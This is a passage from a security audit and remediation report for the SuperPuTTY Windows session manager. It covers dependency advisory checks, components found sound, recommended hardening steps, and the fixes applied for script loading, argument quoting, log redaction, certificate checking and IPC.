| .NET Framework | `v4.8` (`SuperPutty/SuperPutty.csproj:13`) | Legacy Windows-only runtime; `System.Runtime.Remoting` is used for single-instance IPC. No framework memory-safety issues apply to managed code, but modernization to a supported .NET release would enable `ProcessStartInfo.ArgumentList`, modern TLS defaults, and easier dependency management. |
| log4net | `3.6.0` (`SuperPutty.csproj:496-498`) | Latest stable version observed on NuGet as of review date. OSV query returned no advisories for `log4net` `3.6.0`. |
| SSH.NET | `2026.0.1` (`SuperPutty.csproj:502-504`) | Latest version observed on NuGet. OSV query returned no advisories for `SSH.NET` `2026.0.1`. Its default host-key behavior still requires application-level verification. |
| DockPanelSuite.ThemeVS2005 | `3.1.0` (`SuperPutty.csproj:493-495`) | NuGet lists `3.1.1` as a newer release. OSV query returned no advisories for `3.1.0`; updating is still recommended. |
| Microsoft.VisualBasic | `10.3.0` (`SuperPutty.csproj:499-501`) | OSV query returned no advisories for `10.3.0`; used for `Interaction.InputBox` in the SPSL `PROMPT` command. |

Dependency results are point-in-time checks against the OSV API and are not a substitute for an ongoing software-composition-analysis process.

## Areas Reviewed and Found OK

- **Typed XML handling:** `SessionData.LoadSessionsFromFile` uses `XmlSerializer.Deserialize(TextReader)` (`SuperPutty/Data/SessionData.cs:424,433-435,467-469`), and PuTTYCM import uses `XmlDocument.Load` (`SuperPutty/Data/PuttyDataHelper.cs:90-91`). No DTD/XXE exploitation was demonstrated: .NET Framework 4.8 defaults for these parsers are DTD-prohibited/null-resolver. Nevertheless, explicitly configuring `XmlReaderSettings` with `DtdProcessing = DtdProcessing.Prohibit` and `XmlResolver = null` is recommended hardening.
- **No unsafe binary deserialization:** No `BinaryFormatter`, `SoapFormatter`, or arbitrary `DataContractSerializer` use on untrusted input was found. The update JSON parser deserializes a fixed `GitRelease` type.
- **Update mechanism:** The update check uses a fixed HTTPS GitHub API endpoint (`SuperPutty/frmSuperPutty.cs:1800-1805`), parses only version/URL fields, and opens the release URL after user confirmation (`:1821-1828`). It does not download or execute an update binary automatically.
- **TLS baseline:** `ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12` is set at startup (`SuperPutty/Program.cs:50-52`). No global certificate-validation bypass was found; the wfreerdp issue is isolated to M-4.
- **No hardcoded production secrets:** The only hardcoded credential-like string found is the prototype placeholder `"something"` in `ctlSshNetPanel.cs:44`, which is reported as L-1 rather than treated as a real secret.
- **Native code surface:** `DllImport` declarations are limited to Win32 UI/window management helpers (`Gui/DpiUtils.cs`, `Gui/ListViewExtensions.cs`, `Utils/NativeMethods.cs`). No memory-corruption-prone custom native parsing was identified.
- **File writes/temp files:** No attacker-controlled temporary-file creation was found. Writes are to user-selected session/layout files and the fixed log path under `%TEMP%`; backup deletion uses a filename-derived pattern in the same directory (`SessionData.cs:611-640`), with limited untrusted-input exposure.
- **Manifest/privilege:** `app.manifest` requests `asInvoker` with `uiAccess="false"` (`SuperPutty/app.manifest`), so the application does not auto-elevate.
- **QuickSelector filtering:** `QuickSelector.FormatFilterString` constructs a `DataView.RowFilter` (`SuperPutty/Gui/QuickSelector.cs:38-63`), not a server-side SQL query. Input is user-local and not a SQL injection boundary.

## Recommended Next Steps

1. **Treat session and layout files as untrusted configuration.** Require explicit approval before executing SPSL, block automatic HTTP(S)/UNC script retrieval by default, and add script integrity/size/timeout controls. Disable or allowlist `CollectionLocation` auto-fetching and add recursion limits.
2. **Centralize process argument construction.** Replace all string-concatenated command lines with a well-tested Windows argv quoting helper (or migrate to `ProcessStartInfo.ArgumentList`), and add tests for quotes, spaces, dashes, backslashes, and remote filenames.
3. **Remove credentials from logs and command lines.** Redact `-pw`/`-password`/URI userinfo, stop logging terminal commands and raw argv, lower the default log level, and remove password arguments from pscp/VNC/FileZilla/WinSCP/PuTTY launches in favor of agent or stdin-based authentication.
4. **Fix transport verification.** Remove `/cert-ignore` from wfreerdp; either remove the unused SSH.NET prototype panel or implement host-key verification and real authentication.
5. **Harden IPC and configuration trust.** Replace unauthenticated .NET Remoting with a current-user-only named pipe or window message, or remove the remote `Run` surface. Replace reflection-based type activation with explicit allowlists and validate settings-file ACLs/locations.
6. **Add security regression coverage and SCA.** Add unit tests for argument quoting, log redaction, script approval, and collection recursion/depth limits. Update `DockPanelSuite.ThemeVS2005` to `3.1.1` and run an automated dependency/vulnerability scan in CI.
7. **Plan a .NET modernization.** Moving off .NET Framework 4.8 and `System.Runtime.Remoting` will simplify secure argument handling, TLS defaults, and long-term patching.

---

## Remediation Applied (2026-12-14)

All findings in the table above have been addressed in the working tree:

| ID | Fix |
|---|---|
| H-1 | Added `Utils/SpslScriptLoader.cs`: remote HTTP(S) and UNC script sources are refused, local scripts are limited to 1 MB, must start with `#!/bin/spsl`, and require explicit user confirmation showing the path and script preview before execution. |
| M-1 | Added `Utils/SecurityHelper.cs` with Windows CRT argument quoting, host/username validation, control-character rejection and UNC detection. Applied to PuTTY, pscp (`PscpClient` and `PscpTransfer`), VNC, RDP, Cygterm, Mintty and FileZilla/WinSCP launch paths. Remote directory listing names containing quotes or control characters are rejected; FileZilla/WinSCP URI fields are validated and escaped. |
| M-2 | `SessionData.LoadSessionsFromFile` now requires user confirmation for remote collections, rejects UNC paths, enforces a 10 s timeout, 4 MB response/file cap, maximum collection depth of 5, per-branch cycle detection, safe XML reader settings (`DtdProcessing.Prohibit`, `XmlResolver = null`) and fixes the `CollectionLocation`/`SPSLFileName` assignment bug. |
| M-3 | Logs redact `-pw`, `-password` and URI credentials (`CommandLineOptions.RedactSecrets`); terminal command contents and setting values are no longer logged; root log level lowered to INFO; plaintext `-pw` arguments are now consistently gated by `AllowPlainTextPuttyPasswordArg` across PuTTY, pscp, VNC and FileZilla/WinSCP; pscp upload arguments are redacted. |
| M-4 | Removed `/cert-ignore` from the wfreerdp command line. |
| L-1 | Removed the unused `ctlSshNetPanel` prototype files from the project and removed the now-unused SSH.NET package reference. |
| L-2 | Replaced unauthenticated .NET Remoting IPC with a named pipe restricted by a current-user-only ACL (`SingleInstanceHelper`), with bounded message size/argument count; removed `System.Runtime.Remoting` reference. |
| L-3 | Replaced `Type.GetType`/`Activator.CreateInstance` type activation in `WindowActivator` and `TabSwitcher` with explicit built-in allowlists. |
| L-4 | Quoted layout names and session IDs with the centralized argument quoting helper before starting a new instance. |
| L-5 | Layout rename now validates names via `SecurityHelper.IsValidLayoutName` (rejects separators, `..`, reserved device names and invalid characters) and verifies the resolved destination stays inside the layouts directory. |
| Hardening | Added DTD-prohibiting `XmlReaderSettings` to PuTTYCM import (`PuttyDataHelper`) and portable settings loading (`PortableSettingsProvider`); validated the update release URL is an expected HTTPS GitHub URL before opening. Updated `DockPanelSuite.ThemeVS2005` to `3.1.1`. |

### CVE / advisory verification

- **SuperPuTTY itself:** no published CVEs found in NVD/OSV/GitHub advisory searches. The only historical dependency-related issue in the tracker was `jimradford/superputty#840` (CVE-2018-1285 in old log4net versions), already fixed in log4net >= 2.0.10.
- **log4net 3.6.0:** not affected by GHSA-2cwj-8chv-9pp9 (fixed 2.0.10), GHSA-4f7c-pmjv-c25w (fixed 3.3.0), or GHSA-f9fr-w54q-772h (fixed 1.2.10).
- **SSH.NET 2026.0.1:** not affected by GHSA-72p8-v4hg-v45p (fixed 2020.0.2), GHSA-mggc-4xg6-vcxf or GHSA-q939-rpr3-3284 (both fixed 2026.0.0). Package removed as it is no longer referenced.
- **DockPanelSuite.ThemeVS2005 / DockPanelSuite:** no OSV advisories; updated to 3.1.1.
- **Microsoft.VisualBasic 10.3.0:** no OSV advisories.
- **.NET Framework 4.8:** legacy runtime; no application-specific CVEs attributable to SuperPuTTY.

### Verification notes

- All 120 project C# sources compile cleanly with Mono `mcs` against the pinned log4net/DockPanelSuite packages (syntax/API check; full Windows MSBuild and UI testing were not available in this environment).
- Helper tests verified Windows argument quoting, log redaction, layout-name validation, host validation and UNC detection.
- Residual by-design behavior: `ExtraArgs` remains a pass-through for user-configured PuTTY/other client options (control characters rejected); plain-text password arguments remain available only when the user explicitly enables `AllowPlainTextPuttyPasswordArg`; local SPSL scripts require confirmation each time they are opened.
